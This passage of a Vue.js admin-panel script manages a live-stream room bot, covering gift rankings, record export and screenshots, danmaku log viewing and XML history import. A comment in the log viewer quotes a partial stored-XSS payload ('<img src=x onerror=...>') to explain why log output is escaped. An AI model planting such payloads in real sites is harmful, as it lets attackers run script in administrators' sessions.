                    // 请求本身失败（断网/服务重启）同样是「没检查成」，不是「失效」
                    acct.credential_ok = null;
                    acct.credential_unknown = true;
                    acct.credential_error = e.message || String(e);
                }
                finally { acct.verifying = false; }
            }
            verifyingAll.value = false;
            _verifyProcessing = false;
        }
        async function verifyAccount(uid) {
            const acct = accounts.value.find(a => a.uid === uid);
            if (!acct || acct.verifying) return;
            if (verifyQueue.value.includes(uid)) return;
            verifyQueue.value.push(uid);
            _processVerifyQueue();
        }
        async function verifyAllAccounts() {
            if (!accounts.value.length) return;
            verifyingAll.value = true;
            for (const a of accounts.value) {
                if (!a.verifying && !verifyQueue.value.includes(a.uid)) {
                    verifyQueue.value.push(a.uid);
                }
            }
            _processVerifyQueue();
        }

        // ── Ranking ──
        async function loadRankingAllTime() {
            // 清空两个日期 = 不限区间（后端 _day_bounds 收到空串就不过滤）
            rStart.value = '';
            rEnd.value = '';
            await loadRanking();
        }
        async function loadRanking() {
            errRanking.value = '';
            ranking.value = [];
            const roomId = selectedRoom.value?.room_id;
            if (!roomId) return;
            // 日期校验：确保 start <= end
            if (rStart.value && rEnd.value && rStart.value > rEnd.value) {
                errRanking.value = '起始日期不能晚于终止日期';
                return;
            }
            try {
                const res = await fetch(`/api/rooms/${roomId}/ranking?rStart=${rStart.value}&rEnd=${rEnd.value}&rType=${rType.value}`);
                if (!res.ok) { const txt = await res.text(); throw new Error(txt.slice(0,80)); }
                const data = await res.json();
                if (!_roomStillCurrent(roomId)) return;   // 切房间了，这份是上家的
                ranking.value = (data.ranking || []).map(u => ({
                    uid: u.uid, uname: u.uname, total_val: u.total,
                    total_profit: u.total_profit || 0
                }));
            } catch(e) { errRanking.value = '加载失败: ' + e.message; }
            await nextTick();
            updateChart();
            loadGuards();
        }
        function updateChart() {
            const canvas = document.getElementById('chartRank');
            if (!canvas) return;
            if (chartInst) chartInst.destroy();
            if (!ranking.value.length) return;
            chartInst = new Chart(canvas, {
                type: 'bar',
                data: {
                    labels: ranking.value.map(u=>u.uname),
                    datasets: [{
                        label: '送礼价值',
                        data: ranking.value.map(u=>Number(u.total_val)),
                        backgroundColor: 'rgba(59,130,246,0.6)',
                        borderRadius: 4
                    }]
                },
                options: { responsive: true, maintainAspectRatio: false, plugins: { legend: { display: false } } }
            });
        }

        // ── Export ──
        async function loadUserDates() {
            const roomId = selectedRoom.value?.room_id;
            if (!roomId) return;

            if (eModeAll.value || !eUid.value) {
                // 「所有人」模式，或者**还没填 UID**：都把「哪些天有数据」画出来。
                // 以前没填 UID 时直接 return，日历里所有日期都是灰的、点不动 ——
                // 而用户并不知道必须先填 UID，看到的就是「导出页坏了 / 统计没了」
                // （731baa4 修的是同一类现象的另一处：进页面没加载日期 → 全月灰色）。
                try {
                    const res = await fetch(`/api/rooms/${roomId}/all_dates`);
                    if (!res.ok) {
                        // 以前这里直接 return：日程表全灰，用户以为「这个月没数据」
                        errExport.value = '读取有数据的日期失败：' + (await res.text()).slice(0, 80);
                        return;
                    }
                    const arr = await res.json();
                    if (!Array.isArray(arr)) {
                        errExport.value = '读取有数据的日期失败：' + JSON.stringify(arr).slice(0, 80);
                        return;
                    }
                    eAllUserDates.value = arr;
                    exportDatesSet.value = new Set(arr);
                } catch(e) { errExport.value = '读取有数据的日期失败：' + e.message; }
                return;
            }

            try {
                const res = await fetch(`/api/rooms/${roomId}/user_dates?uid=${eUid.value}`);
                if (!res.ok) {
                    errExport.value = '读取该用户有数据的日期失败：' + (await res.text()).slice(0, 80);
                    return;
                }
                const arr = await res.json();
                if (!Array.isArray(arr)) {
                    errExport.value = '读取该用户有数据的日期失败：' + JSON.stringify(arr).slice(0, 80);
                    return;
                }
                exportDates.value = arr;
                exportDatesSet.value = new Set(arr);
            } catch(e) { errExport.value = '读取该用户有数据的日期失败：' + e.message; }
        }
        function onModeChange() {
            showCalendar.value = false;
            exportList.value = [];
            errExport.value = '';
            eSelectedDates.value = eModeAll.value ? [] : [serverToday.value];
            eDate.value = serverToday.value;
            loadUserDates();
        }
        function onUidInput() {
            showCalendar.value = false;
            exportList.value = [];
            errExport.value = '';
            loadUserDates();
        }
        // 排序辅助函数（已迁移到 exportCols computed 中）
        // 保留空函数供 watch 调用时安全
        function onSortChange($event) {
            eSort.value = $event.target.value;
        }
        function toggleDate(ymd) {
            // 多选模式（单用户和所有人模式都可以多选）
            const arr = eSelectedDates.value.slice();
            const idx = arr.indexOf(ymd);
            if (idx >= 0) {
                arr.splice(idx, 1);
            } else {
                arr.push(ymd);
            }
            eSelectedDates.value = arr;
        }
        // 月份加减必须归一到 0..11 并同步年份。
        // 原来模板里直接写 `calMonth--` / `calMonth++`：
        //   - 12 月点「>」→ calMonth=12 → 标题「2026年13月」，
        //     `new Date(2026, 12, 1)` 其实是 2027-01，但 ymd 拼成 2026-13-xx，
        //     跟任何真实日期都对不上 → 整个月 0 天可选，翻页等于死路；
        //   - 1 月点「<」→ calMonth=-1 → 标题「2026年0月」，ymd 变 2026-00-xx。
        //     也就是「12 月想看 1 月」「1 月想看 12 月」这两条路彻底走不通。
        function stepMonth(yearRef, monthRef, delta) {
            const d = new Date(yearRef.value, monthRef.value + delta, 1);
            yearRef.value = d.getFullYear();
            monthRef.value = d.getMonth();
        }
        function calStepMonth(delta) { stepMonth(calYear, calMonth, delta); }
        function dmStepMonth(delta) { stepMonth(dmCalYear, dmCalMonth, delta); }
        function selectAllDatesInRange() {
            const arr = eSelectedDates.value.slice();
            calDays.value.forEach(day => {
                if (day && day.hasData && arr.indexOf(day.ymd) === -1) arr.push(day.ymd);
            });
            eSelectedDates.value = arr;
        }
        function clearSelectedDates() {
            eSelectedDates.value = [];
        }
        async function applyMultiDateExport() {
            showCalendar.value = false;
            await loadExport();
        }
        function pickDate(ymd) {
            eDate.value = ymd;
            eSelectedDates.value = [ymd];
            showCalendar.value = false;
            loadExport();
        }
        async function loadExport() {
            errExport.value = '';
            exportList.value = [];
            loadingExport.value = true;
            const roomId = selectedRoom.value?.room_id;
            if (!roomId) { loadingExport.value = false; return; }

            if (eModeAll.value) {
                // 所有人模式
                const sel = eSelectedDates.value.slice().sort();
                let dateFrom = '', dateTo = '';
                if (sel.length === 1) {
                    dateFrom = sel[0];
                    dateTo = sel[0];
                } else if (sel.length > 1) {
                    dateFrom = sel[0];
                    dateTo = sel[sel.length-1];
                } else {
                    errExport.value = '请至少选择一个日期';
                    loadingExport.value = false;
                    return;
                }
                try {
                    const params = new URLSearchParams({ gift_type: eType.value, sort: eSort.value });
                    // 多选日期必须原样传过去：取 min/max 会把中间没选的日子一起导出
                    if (sel.length > 1) params.set('dates', sel.join(','));
                    if (dateFrom) params.set('date_from', dateFrom);
                    if (dateTo) params.set('date_to', dateTo);
                    const res = await fetch(`/api/rooms/${roomId}/export_all?${params}`);
                    if (!res.ok) { const txt = await res.text(); errExport.value = '请求失败: ' + txt.slice(0,80); loadingExport.value = false; return; }
                    // 行数被截断时明确说出来：这一页是给人看/截图的，
                    // 几万条会让浏览器直接卡死，所以后端最多给 _EXPORT_MAX_ROWS 条。
                    // 以前什么都不说，用户以为「这个月就这么多礼物」。
                    if (res.headers.get('X-Ayabot-Truncated') === '1') {
                        const total = res.headers.get('X-Ayabot-Total-Rows') || '?';
                        // 按时间排序时后端会提前停（不扫全表），这时 total 换成
                        // 「原始记录条数」—— 合并后的条数没法在不全量扫的情况下算出来。
                        // 两种说法必须区分开，否则用户会以为数据少了。
                        const raw = res.headers.get('X-Ayabot-Total-Raw') === '1';
                        const exact = res.headers.get('X-Ayabot-Total-Exact') !== '0';
                        const what = exact ? `共 ${total} 条` : (raw ? `原始记录 ${total} 条` : `至少 ${total} 条`);
                        errExport.value = `数据较多（${what}），这里只显示排序后的前部分。`
                            + '请缩小日期范围，或直接用「数据管理」里的导出。';
                    }
                    const data = await res.json();
                    exportList.value = (data || []).map((item, idx) => ({
                        ...item,
                        id: item.id || idx,
                        gift_num: item.gift_num || 0,
                        price: item.actual_value || 0,
                        ts: typeof item.ts === 'number' ? item.ts : 0,
                        avatar: item.avatar || '',
                        guard_level: item.guard_level || 0,
                        gift_icon: item.gift_icon || '',
                    }));
                    if (!exportList.value.length && !errExport.value) {
                        errExport.value = '所选日期范围内无送礼记录';
                    }
                } catch(e) { errExport.value = '加载失败: ' + e.message; }
                loadingExport.value = false;
                return;
            }

            // 单用户模式（同样支持多选日期）
            if (!eUid.value) { errExport.value = '请填写 UID'; loadingExport.value = false; return; }
            const sel2 = eSelectedDates.value.slice().sort();
            let dateFrom2 = '', dateTo2 = '';
            if (sel2.length === 1) {
                dateFrom2 = sel2[0];
                dateTo2 = sel2[0];
            } else if (sel2.length > 1) {
                dateFrom2 = sel2[0];
                dateTo2 = sel2[sel2.length-1];
            } else {
                errExport.value = '请至少选择一个日期';
                loadingExport.value = false;
                return;
            }
            try {
                const params = new URLSearchParams({ gift_type: eType.value, sort: eSort.value, uid: eUid.value });
                if (sel2.length > 1) params.set('dates', sel2.join(','));
                if (dateFrom2) params.set('date_from', dateFrom2);
                if (dateTo2) params.set('date_to', dateTo2);
                const res = await fetch(`/api/rooms/${roomId}/export_all?${params}`);
                if (!res.ok) { const txt = await res.text(); errExport.value = '请求失败: ' + txt.slice(0,80); loadingExport.value = false; return; }
                // **按用户筛选的这条路径以前不读这两个响应头** —— 超过上限时
                // 静默只显示前 3000 条，而界面上写的是「该用户的送礼记录」，
                // 用户会以为这个月就这么多。和上面那条路径保持同一口径。
                if (res.headers.get('X-Ayabot-Truncated') === '1') {
                    const total = res.headers.get('X-Ayabot-Total-Rows') || '?';
                    errExport.value = `数据较多（共 ${total} 条），这里只显示排序后的前部分。`
                        + '请缩小日期范围，或直接用「数据管理」里的导出。';
                }
                const data = await res.json();
                exportList.value = (data || []).map((item, idx) => ({
                    ...item,
                    id: item.id || idx,
                    gift_num: item.gift_num || 0,
                    price: item.actual_value || 0,
                    ts: typeof item.ts === 'number' ? item.ts : 0,
                    avatar: item.avatar || '',
                    guard_level: item.guard_level || 0,
                    gift_icon: item.gift_icon || '',
                }));
                if (exportList.value.length) {
                    eName.value = exportList.value[0].uname || '';
                } else {
                    errExport.value = '该用户所选日期范围内无送礼记录';
                }
            } catch(e) { errExport.value = '加载失败: ' + e.message; }
            loadingExport.value = false;
        }
        async function captureExport() {
            exporting.value = true;
            const el = document.getElementById('capture');
            if (!el) { exporting.value = false; return; }
            if (typeof window.modernScreenshot === 'undefined') { alert('截图库加载中，请稍后重试'); exporting.value = false; return; }
            // 0. 先确保原 DOM 所有图片已加载完成
            const origImgs = Array.from(el.querySelectorAll('img'));
            await Promise.all(origImgs.map(img => {
                if (img.complete && img.naturalWidth > 0) return Promise.resolve();
                return new Promise(resolve => { img.onload = resolve; img.onerror = resolve; });
            }));
            // 多等一帧让浏览器完成布局
            await new Promise(r => requestAnimationFrame(r));

            // 1. 【精准测量】在克隆前拿到原 DOM 真实内容尺寸
            const innerGrid = el.querySelector('.capture-grid') || el.querySelector('.capture-inner') || el;
            const targetWidth = innerGrid.scrollWidth;
            const targetHeight = el.scrollHeight;

            // 2. 离屏克隆
            const clone = el.cloneNode(true);

            // 3. 在挂载前给所有 img 补上 crossorigin，确保 Canvas 可读
            clone.querySelectorAll('img').forEach(img => {
                // 如果是已通过 proxy 加载的本地图片，不需要 crossorigin
                const src = img.getAttribute('src') || '';
                if (src.startsWith('/api/proxy_image')) {
                    // 跳过已缓存的本地代理图片
                } else {
                    img.setAttribute('crossorigin', 'anonymous');
                }
            });

            // 4. 锁定克隆节点宽高
            clone.style.width = targetWidth + 'px';
            clone.style.minWidth = targetWidth + 'px';
            clone.style.maxWidth = targetWidth + 'px';
            clone.style.overflow = 'visible';
            clone.style.overflowX = 'visible';
            clone.style.maxHeight = 'none';

            // 5. 挂载到离屏容器
            const container = document.createElement('div');
            container.style.position = 'fixed';
            container.style.left = '-9999px';
            container.style.top = '0';
            container.style.zIndex = '-1000';
            container.style.pointerEvents = 'none';
            container.className = document.body.className;
            container.appendChild(clone);
            document.body.appendChild(container);

            // 6. 等待克隆中的所有图片完全加载
            await Promise.all(Array.from(clone.querySelectorAll('img')).map(img => {
                // 强制重新加载（克隆后浏览器可能用缓存，但 crossorigin 变化需要重载）
                if (img.complete && img.naturalWidth > 0) return Promise.resolve();
                return new Promise(resolve => {
                    let done = false;
                    img.onload = () => { if (!done) { done = true; resolve(); } };
                    img.onerror = () => { if (!done) { done = true; resolve(); } };
                    // 超时保护：5秒后无论如何继续
                    setTimeout(() => { if (!done) { done = true; resolve(); } }, 5000);
                });
            }));

            // 7. 等两帧完成布局重排与字体/图片渲染
            await new Promise(r => requestAnimationFrame(r));
            await new Promise(r => requestAnimationFrame(r));
            // 额外加 200ms 确保 modernScreenshot 内部也完成
            await new Promise(r => setTimeout(r, 200));

            try {
                const dataUrl = await window.modernScreenshot.domToPng(clone, {
                    scale: 2,
                    backgroundColor: null,
                    width: targetWidth,
                    height: targetHeight,
                    features: {
                        router: false,
                    },
                });
                const link = document.createElement('a');
                const dateStr = eDateLabel.value || eDate.value;
                const namePart = eModeAll.value ? '所有人' : (eName.value || eUid.value);
                link.download = `${namePart}_${dateStr}_礼物明细.png`;
                link.href = dataUrl;
                link.click();
            } catch(e) {
                alert('导出失败: ' + e.message);
            } finally {
                exporting.value = false;
                if (container.parentNode) container.parentNode.removeChild(container);
            }
        }
        // 后台任务内部名 → 用户能看懂的功能名
        const BG_TASK_LABELS = {
            _message_worker: '发消息',
            _periodic_message_loop: '定时消息',
            _heartbeat_loop: '心跳上报',
            _credential_watch_loop: '凭证刷新',
        };
        function bgDeadLabel(name) { return BG_TASK_LABELS[name] || name; }

        function fmtDateTime(ts, showDate) {
            if (!ts) return '';
            const d = new Date(ts * 1000);
            if (showDate) {
                const mo = String(d.getMonth()+1).padStart(2,'0');
                const dd = String(d.getDate()).padStart(2,'0');
                return `${mo}-${dd} ${d.toLocaleTimeString('zh-CN', {hour:'2-digit',minute:'2-digit'})}`;
            }
            return d.toLocaleTimeString('zh-CN', {hour:'2-digit',minute:'2-digit'});
        }
        function gotoExport(uid, uname) {
            eModeAll.value = false;
            eUid.value = uid;
            eName.value = uname || '';
            roomSubTab.value = 'export';
            showCalendar.value = false;
            const today = serverToday.value;
            eSelectedDates.value = [today];
            eDate.value = today;
            exportDates.value = [];
            exportList.value = [];
            errExport.value = '';
            loadUserDates();
        }

        // ── Delete ──
        async function confirmDelete(type) {
            if (!delDate.value) { delResult.value = '请选择日期'; return; }
            const label = type === 'gift' ? '送礼' : '弹幕';
            if (!confirm(`确定删除 ${delDate.value} 之前的所有${label}记录？此操作不可恢复！`)) return;
            const roomId = selectedRoom.value?.room_id;
            if (!roomId) return;
            try {
                const res = await fetch(`/api/rooms/${roomId}/delete_old`, {
                    method: 'POST',
                    headers: {'Content-Type':'application/json'},
                    body: JSON.stringify({date: delDate.value, type: type})
                });
                if (!res.ok) throw new Error((await res.text()).slice(0,80));
                const data = await res.json();
                const parts = [];
                if (data.deleted_gifts > 0) parts.push(`${data.deleted_gifts} 条送礼`);
                if (data.deleted_guards > 0) parts.push(`${data.deleted_guards} 条上舰`);
                if (data.deleted_danmaku > 0) parts.push(`${data.deleted_danmaku} 条弹幕`);
                const done = parts.length ? `已删除 ${parts.join('、')}` : '没有需要删除的数据';
                // 把备份路径显示出来：这是用户唯一的后悔药
                delResult.value = data.backup_path
                    ? `${done}。删除前已备份：${data.backup_path}`
                    : `${done}（未生成备份：数据库过大或备份失败）`;
            } catch(e) { delResult.value = '删除失败: ' + e.message; }
        }

        // ── 历史数据导入（录播弹幕 XML） ──
        const xmlFiles = ref([]);
        const xmlBusy = ref(false);
        const xmlPreview = ref([]);
        const xmlMsg = ref('');
        const xmlMsgOk = ref(false);
        const xmlError = ref('');
        const xmlImports = ref([]);
        const xmlSkipOverlap = ref(true);
        const xmlFileInput = ref(null);

        // 换房间时必须把导入状态清干净：否则在房间 A 选的文件/预检结果会留在界面上，
        // 到房间 B 一点「导入」就导进了 B（文件是 A 的，房间是 B 的）
        Vue.watch(() => selectedRoom.value?.room_id, () => {
            xmlFiles.value = [];
            xmlPreview.value = [];
            xmlMsg.value = '';
            xmlError.value = '';
            xmlImports.value = [];
            if (xmlFileInput.value) xmlFileInput.value.value = '';
        });

        function onXmlFilesPicked(e) {
            xmlFiles.value = Array.from(e.target.files || []);
            xmlPreview.value = [];
            xmlMsg.value = '';
            xmlError.value = '';
        }
        function fmtDay(ts) {
            if (!ts) return '';
            const d = new Date(ts * 1000);
            return `${d.getMonth() + 1}月${d.getDate()}日`;
        }
        function fmtRange(stats) {
            const a = stats?.start_ts, b = stats?.end_ts;
            if (!a) return '未知';
            const d = new Date(a * 1000);
            const pad = (n) => String(n).padStart(2, '0');
            const head = `${d.getFullYear()}-${pad(d.getMonth() + 1)}-${pad(d.getDate())} ${pad(d.getHours())}:${pad(d.getMinutes())}`;
            return stats.start_ts === stats.end_ts ? head : `${head} 起`;
        }
        async function xmlUpload(file, dryRun) {
            const rid = selectedRoom.value?.room_id;
            if (!rid) return null;
            const qs = `?dry_run=${dryRun ? 1 : 0}&skip_overlap=${xmlSkipOverlap.value ? 1 : 0}`;
            const res = await fetch(`/api/rooms/${rid}/import/danmaku-xml${qs}`, {
                method: 'POST',
                credentials: 'include',
                // 直接把文件当请求体：后端自己解析，不依赖 multipart
                // 文件名要先 encodeURIComponent：HTTP 头只能放 ISO-8859-1，
                // 中文文件名直接放进去会让 fetch 抛 TypeError（请求发不出去）
                headers: {'X-Filename': encodeURIComponent(file.name),
                          'Content-Type': 'application/xml'},
                body: file,
            });
            if (res.status === 401) { loggedIn.value = false; return null; }
            const text = await res.text();
            try { return JSON.parse(text); }
            catch (e) { return {ok: false, error: (text || res.status).toString().slice(0, 200)}; }
        }
        async function xmlDryRun() {
            if (!xmlFiles.value.length) return;
            xmlBusy.value = true;
            xmlError.value = '';
            xmlMsg.value = '';
            xmlPreview.value = [];
            try {
                for (const f of xmlFiles.value) {
                    const data = await xmlUpload(f, true);
                    if (!data) return;
                    xmlPreview.value.push({
                        name: f.name,
                        file: f,          // 直接抱 File 引用：按名字反查会在「多目录下同名文件」时拿错
                        ok: !!data.ok,
                        error: data.error || '',
                        stats: data.stats || {},
                    });
                }
                if (!xmlPreview.value.some((p) => p.ok)) {
                    xmlError.value = '这些文件都没法导入，原因见上面。';
                }
            } catch (e) {
                xmlError.value = '预检失败: ' + e.message;
            } finally { xmlBusy.value = false; }
        }
        async function xmlDoImport() {
            if (!xmlPreview.value.length) return;
            const okOnes = xmlPreview.value.filter((p) => p.ok);
            if (!okOnes.length) { xmlError.value = '没有可以导入的文件'; return; }
            const totalGifts = okOnes.reduce((s, p) => s + (p.stats.gifts || 0), 0);
            const totalGuards = okOnes.reduce((s, p) => s + (p.stats.guards || 0), 0);
            if (!confirm(`确定导入 ${okOnes.length} 个文件？\n共 ${totalGifts} 条礼物、${totalGuards} 条上舰记录。\n导入后可以在这里整批撤销。`)) return;
            xmlBusy.value = true;
            xmlMsg.value = '';
            xmlError.value = '';
            let gifts = 0, guards = 0, dup = 0, skipped = 0, failed = 0, guardDup = 0;
            try {
                for (const p of okOnes) {
                    const f = p.file;
                    if (!f) continue;
                    const data = await xmlUpload(f, false);
                    if (!data || !data.ok) { failed++; continue; }
                    const st = data.stats || {};
                    gifts += st.inserted || 0;
                    guards += st.guards_inserted || 0;
                    dup += st.skipped_duplicate || 0;
                    skipped += st.skipped_overlap || 0;
                    guardDup += st.guards_duplicate || 0;
                }
                const parts = [`新增 ${gifts} 条礼物`];
                if (guards) parts.push(`${guards} 条上舰`);
                if (dup) parts.push(`跳过重复 ${dup} 条`);
                if (skipped) parts.push(`跳过重叠 ${skipped} 条`);
                if (guardDup) parts.push(`${guardDup} 条上舰已存在`);
                if (failed) parts.push(`${failed} 个文件失败`);
                // 排行榜要手动点「查询」才会重新拉，这里明说一句，免得用户以为没导进去
                xmlMsg.value = '✅ 导入完成：' + parts.join('、') + '。到「送礼排行」点「查询」即可看到';
                xmlMsgOk.value = failed === 0;
                // 只清预检结果、保留已选文件：用户想再确认一次「重复导入不会重复计数」时直接点预检即可
                xmlPreview.value = [];
                await loadXmlImports();
            } catch (e) {
                xmlMsg.value = '导入失败: ' + e.message;
                xmlMsgOk.value = false;
            } finally { xmlBusy.value = false; }
        }
        async function loadXmlImports() {
            const rid = selectedRoom.value?.room_id;
            if (!rid) return;
            try {
                const res = await fetch(`/api/rooms/${rid}/imports`, {credentials: 'include'});
                if (!res.ok) return;
                const data = await res.json();
                xmlImports.value = data.imports || [];
            } catch (e) { /* ignore */ }
        }
        async function xmlUndoImport(imp) {
            const rid = selectedRoom.value?.room_id;
            if (!rid) return;
            if (!confirm(`撤销「${imp.name}」这次导入？\n会删除它写入的 ${imp.gift_events} 条礼物` +
                         (imp.guard_events ? `、${imp.guard_events} 条上舰` : '') + '，并同步扣回月度统计。\n此操作不可恢复。')) return;
            try {
                const res = await fetch(`/api/rooms/${rid}/imports?source=${encodeURIComponent(imp.source)}`, {
                    method: 'DELETE', credentials: 'include',
                });
                const data = await res.json();
                if (!res.ok || !data.ok) throw new Error(data.error || res.status);
                xmlMsg.value = `✅ 已撤销，删除 ${data.deleted} 条礼物` +
                               (data.guard_deleted ? `、${data.guard_deleted} 条上舰` : '');
                xmlMsgOk.value = true;
                await loadXmlImports();
            } catch (e) {
                xmlMsg.value = '撤销失败: ' + e.message;
                xmlMsgOk.value = false;
            }
        }

        // ── 房间 API 配置 ──
        async function loadRoomApiConfig() {
            const rid = selectedRoom.value?.room_id;
            if (!rid) return;
            try {
                const res = await fetch(`/api/rooms/${rid}/api_config`);
                if (!res.ok) {
                    // 配置文件坏了 / 房间不见了：不能默默 return，否则界面继续显示
                    // 上一次读到的「已开启 + 旧密钥」，用户以为一切正常。
                    let why = '';
                    try { why = (await res.json()).error || ''; } catch (_) {}
                    apiMsg.value = why || `读取 API 配置失败（HTTP ${res.status}）`;
                    apiMsgOk.value = false;
                    return;
                }
                const data = await res.json();
                roomApiEnabled.value = data.api_enabled;
                roomApiUrl.value = data.api_url || '';
                roomApiFullKey.value = data.full_key || '';
            } catch(e) {}
        }

        async function toggleRoomApi() {
            const rid = selectedRoom.value?.room_id;
            if (!rid) return;
            roomApiBusy.value = true;
            apiMsg.value = '';
            apiMsgOk.value = false;
            try {
                const res = await fetch(`/api/rooms/${rid}/api_toggle`, { method: 'POST' });
                const data = await res.json();
                if (data.ok) {
                    roomApiEnabled.value = data.api_enabled;
                    apiMsg.value = data.message;
                    apiMsgOk.value = true;
                    // 如果开启了且没完整密钥，刷新配置
                    if (data.api_enabled && !roomApiFullKey.value) {
                        await loadRoomApiConfig();
                    }
                } else {
                    apiMsg.value = data.error || '操作失败';
                    apiMsgOk.value = false;
                }
            } catch(e) {
                apiMsg.value = '操作失败: ' + e.message;
            } finally {
                roomApiBusy.value = false;
            }
        }

        async function regenerateRoomApiKey() {
            const rid = selectedRoom.value?.room_id;
            if (!rid) return;
            roomApiBusy.value = true;
            apiMsg.value = '';
            apiMsgOk.value = false;
            try {
                const res = await fetch(`/api/rooms/${rid}/api_regenerate`, { method: 'POST' });
                const data = await res.json();
                if (data.ok) {
                    roomApiEnabled.value = true;
                    roomApiFullKey.value = data.full_key;
                    apiMsg.value = data.message;
                    apiMsgOk.value = true;
                } else {
                    apiMsg.value = data.error || '生成失败';
                }
            } catch(e) {
                apiMsg.value = '生成失败: ' + e.message;
            } finally {
                roomApiBusy.value = false;
            }
        }

        function copyText(text, msgRef) {
            if (!text) return;
            const target = msgRef || 'apiMsg';
            navigator.clipboard.writeText(text).then(() => {
                if (target === 'apiMsg') { apiMsg.value = '✅ 已复制到剪贴板'; apiMsgOk.value = true; }
                setTimeout(() => { if (target === 'apiMsg') apiMsg.value = ''; }, 2000);
            }).catch(() => {
                const ta = document.createElement('textarea');
                ta.value = text;
                document.body.appendChild(ta);
                ta.select();
                document.execCommand('copy');
                document.body.removeChild(ta);
                if (target === 'apiMsg') { apiMsg.value = '✅ 已复制到剪贴板'; apiMsgOk.value = true; }
                setTimeout(() => { if (target === 'apiMsg') apiMsg.value = ''; }, 2000);
            });
        }

        // ── Bot Log ──
        const botLogContent = ref('');
        const logLevel = ref('INFO');
        const logContainer = ref(null);
        async function loadBotLog() {
            const roomId = selectedRoom.value?.room_id;
            if (!roomId) return;
            try {
                const res = await fetch(`/api/rooms/${roomId}/log?lines=500`, {credentials: 'include'});
                if (!res.ok) return;
                const data = await res.json();
                if (!_roomStillCurrent(roomId)) return;   // 切房间了，这份是上家的
                // 这个 sink 是 v-html：错误分支同样要转义，
                // 否则「加载失败: <img onerror=...>」照样能执行
                if (data.error) { botLogContent.value = '加载失败: ' + escapeHtml(data.error); return; }
                const lines = data.lines || [];
                // ⚠️ 必须先 HTML 转义再插 span。
                // bot.log 里带**观众可控**的内容（`danmaku received: text=%s`、
                // `guard welcome: uname=%s`），而这里原来是 `v-html` 直出：
                // 观众把昵称改成 <img src=x onerror=...>、或开个粉丝牌，
                // 管理员一打开日志面板就在自己的会话里执行了对方的脚本
                // （可以改密码、读配置、删房间）。实测 payload 会原样进日志。
                botLogContent.value = lines.map(l => {
                    return escapeHtml(l)
                        .replace(/ERROR/g, '<span class="text-red-400">ERROR</span>')
                        .replace(/WARNING/g, '<span class="text-yellow-400">WARNING</span>')
                        .replace(/INFO/g, '<span class="text-green-300">INFO</span>')
                        .replace(/DEBUG/g, '<span class="text-gray-500">DEBUG</span>');
                }).join('\n');
                setTimeout(() => { if (logContainer.value) logContainer.value.scrollTop = logContainer.value.scrollHeight; }, 50);
            } catch(e) { botLogContent.value = '加载失败: ' + escapeHtml(e.message); }
        }

        async function clearBotLog() {
            if (!selectedRoom.value?.room_id) return;
            if (!confirm('确定清空 Bot 日志？')) return;
            try {
                await fetch(`/api/rooms/${selectedRoom.value.room_id}/log/clear`, {method:'POST', credentials:'include'});
                botLogContent.value = '';
            } catch(e) { /* ignore */ }
        }

        // ── Danmaku Log ──
        async function loadDmDates() {
            const rid = selectedRoom.value?.room_id;
            if (!rid) return;
            try {
                const r = await fetch(`/api/rooms/${rid}/danmaku/dates`, {credentials:'include'});
                if (!r.ok) return;
                dmDates.value = await r.json();
                dmDatesSet.value = new Set(dmDates.value);
            } catch(e) { /* ignore */ }
        }
        function dmToggleDate(ymd) {
            const s = new Set(dmSelectedDates.value);
            if (s.has(ymd)) s.delete(ymd); else s.add(ymd);
            dmSelectedDates.value = s;
        }
        async function loadDanmakuLog() {
            danmakuErr.value = '';
            const roomId = selectedRoom.value?.room_id;
            if (!roomId) return;
            // 选中的日期**原样**发给后端（`dates=` 逗号分隔）。
            // 以前取 sel[0]..sel[last] 当区间：只勾 1 号和 5 号会连带显示中间
            // 没勾的日子，用户以为「筛选没生效」。
            const sel = Array.from(dmSelectedDates.value).sort();
            dmDateFrom.value = sel.length ? sel[0] : '';
            dmDateTo.value = sel.length ? sel[sel.length-1] : '';
            const dq = sel.length ? `&dates=${encodeURIComponent(sel.join(','))}` : '';
            const url = `/api/danmaku_log?room_id=${roomId}&limit=${danmakuLimit.value}&offset=${danmakuOffset.value}${dq}&asc=${dmAsc.value ? 1 : 0}`;
            try {
                const res = await fetch(url, {credentials: 'include'});
                if (res.status === 401) { loggedIn.value = false; return; }
                if (!res.ok) throw new Error((await res.text()).slice(0,80));
                const data = await res.json();
                if (!_roomStillCurrent(roomId)) return;   // 切房间了，这份是上家的
                danmakuRows.value = data.rows || [];
                danmakuTotal.value = data.total || 0;
            } catch(e) { danmakuErr.value = '加载失败: ' + e.message; }
        }
        async function dmExportSelected() {
            const rid = selectedRoom.value?.room_id;
            if (!rid || !dmSelectedDates.value.size) { alert('请先选择日期'); return; }
            const sel = Array.from(dmSelectedDates.value).sort();
            const a = dmAsc.value ? 1 : 0;
            // 同样不能取 min/max：否则「导出选中的 2 天」会多导出中间所有天
            await downloadUrl(`/api/rooms/${rid}/danmaku/export?dates=${encodeURIComponent(sel.join(','))}&asc=${a}`,
                `danmaku_${rid}_${sel.join('_')}.csv`);
        }
        async function clearDanmakuLog() {
            const rid = selectedRoom.value?.room_id;
            if (!rid) return;
            const sel = Array.from(dmSelectedDates.value).sort();
            const label = sel.length ? `所选 ${sel.length} 天的弹幕记录` : '所有弹幕记录';
            // 说清两件事：① 只删勾中的那些天（不取 min/max）；② 会先自动备份。
            if (!confirm(`确定清空${label}？

数据库会先自动备份到 data/backups/，备份保留最近几份。`)) return;
            danmakuErr.value = '';
            try {
                let url = `/api/rooms/${rid}/danmaku/clear`;
                if (sel.length) url += `?dates=${encodeURIComponent(sel.join(','))}`;
                const res = await fetch(url, {method: 'DELETE', credentials: 'include'});
                if (res.status === 401) { loggedIn.value = false; return; }
                if (!res.ok) throw new Error((await res.text()).slice(0,80));
                const data = await res.json();
                danmakuRows.value = [];
                danmakuOffset.value = 0;
                danmakuTotal.value = 0;
                dmSelectedDates.value = new Set();
                await loadDmDates();
                loadDanmakuLog();
            } catch(e) { danmakuErr.value = '清空失败: ' + e.message; }
        }
        function fmtDanmakuTime(ts) {
            if (!ts) return '';
            const d = new Date(ts * 1000);
            return d.toLocaleString('zh-CN', {month:'2-digit',day:'2-digit',hour:'2-digit',minute:'2-digit',second:'2-digit'});
        }
        // 翻页时自动重新加载弹幕
        Vue.watch([danmakuOffset, danmakuLimit], () => {
            if (selectedRoom.value?.room_id) loadDanmakuLog();
        });

        // 切换到数据管理标签时刷新房间 API 配置
        Vue.watch(roomSubTab, (val) => {
            if (val === 'manage' && selectedRoom.value) {
                loadRoomApiConfig();
            }
        });

        // ── LLM Config ──
        async function loadLlmConfig() {
            // 如果当前在房间详情中，从房间配置加载 LLM 设置
            if (selectedRoom.value) {
